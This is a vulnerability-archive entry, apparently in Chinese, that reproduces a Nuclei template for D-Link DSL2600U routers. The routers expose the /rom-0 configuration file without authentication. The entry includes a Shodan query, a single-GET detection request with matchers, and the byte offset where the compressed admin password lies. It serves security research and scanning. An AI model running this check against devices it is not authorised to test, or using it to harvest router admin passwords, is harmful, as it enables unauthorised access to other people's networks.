---
title: 'dlink-dsl2600u-rom0-disclosure: D-Link DSL2600U - Unauthenticated rom-0 Configuration Disclosure'
cve: ''
severity: 高危
type: ''
vendor: d-link
product: D-Link DSL2600U
published: '2026-06-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/dlink-dsl2600u-rom0-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/0APDm0ZSnP936AiP0l_pItupR5IZ8yyriXvnz6WFs1Q5N6po3qaQK9OrQRMPBgjMGi1Nxilw9eSoYEKYlnahzIYLqYBAJYxm5ghU74889m_IYwF8wQSZR2oOV6_OSHX65g4ALveByJwgWJM
references:
- https://radar.offseq.com/threat/d-link-dsl2600u-rom-0-admin-password-disclosure-06264da3
- https://cxsecurity.com/issue/WLB-2026060012
- https://www.exploit-db.com/exploits/52576
- https://s4e.io/tools/d-link-dsl2600u-unauthenticated-rom-0-configuration-disclosure-5240
- https://projectdiscovery.io/nuclei
---

# dlink-dsl2600u-rom0-disclosure: D-Link DSL2600U - Unauthenticated rom-0 Configuration Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0APDm0ZSnP936AiP0l_pItupR5IZ8yyriXvnz6WFs1Q5N6po3qaQK9OrQRMPBgjMGi1Nxilw9eSoYEKYlnahzIYLqYBAJYxm5ghU74889m_IYwF8wQSZR2oOV6_OSHX65g4ALveByJwgWJM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：D-Link DSL2600U
- **收录日期**：2026-06-24
- **PoC 状态**：Public

## 描述

Detected D-Link DSL2600U router was found to expose the /rom-0 binary configuration file without authentication. The file contains the admin password stored as LZS-compressed data at byte offset 8568 (0x2178) with no plaintext copy anywhere in the binary.

## PoC

```yaml
id: dlink-dsl2600u-rom0-disclosure

info:
  name: D-Link DSL2600U - Unauthenticated rom-0 Configuration Disclosure
  author: 0x_Akoko
  severity: high
  description: |
   Detected D-Link DSL2600U router was found to expose the /rom-0 binary configuration file without authentication. The file contains the admin password stored as LZS-compressed data at byte offset 8568 (0x2178) with no plaintext copy anywhere in the binary.
  reference:
    - https://cxsecurity.com/issue/WLB-2026060012
  metadata:
    verified: true
    max-request: 1
    vendor: d-link
    product: dsl-2600u
    shodan-query: DSL-2600U
    tags: dlink,router,misconfig,iot,unauth,disclosure

http:
  - raw:
      - |
        GET /rom-0 HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(header, "RomPager")'
          - 'contains(body, "Hdbgarea")'
          - 'content_length == 16384'
        condition: and
# digest: 4a0a004730450221009c2d50690706c096a540c7cb4f1116d63e712103ebb386df8244012594f2c135022065a6409669e611c46ccb049c63bdd6bb9bc74e95957f439085e36ef67d07cd70:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_dlink-dsl2600u-rom0-disclosure-d-link-dsl2600u-unauthenticated-rom-0-configuration-disclos.yaml`](../../pocs/2026/2026_dlink-dsl2600u-rom0-disclosure-d-link-dsl2600u-unauthenticated-rom-0-configuration-disclos.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/dlink-dsl2600u-rom0-disclosure.yaml
- https://radar.offseq.com/threat/d-link-dsl2600u-rom-0-admin-password-disclosure-06264da3
- https://cxsecurity.com/issue/WLB-2026060012
- https://www.exploit-db.com/exploits/52576
- https://s4e.io/tools/d-link-dsl2600u-unauthenticated-rom-0-configuration-disclosure-5240
- https://projectdiscovery.io/nuclei
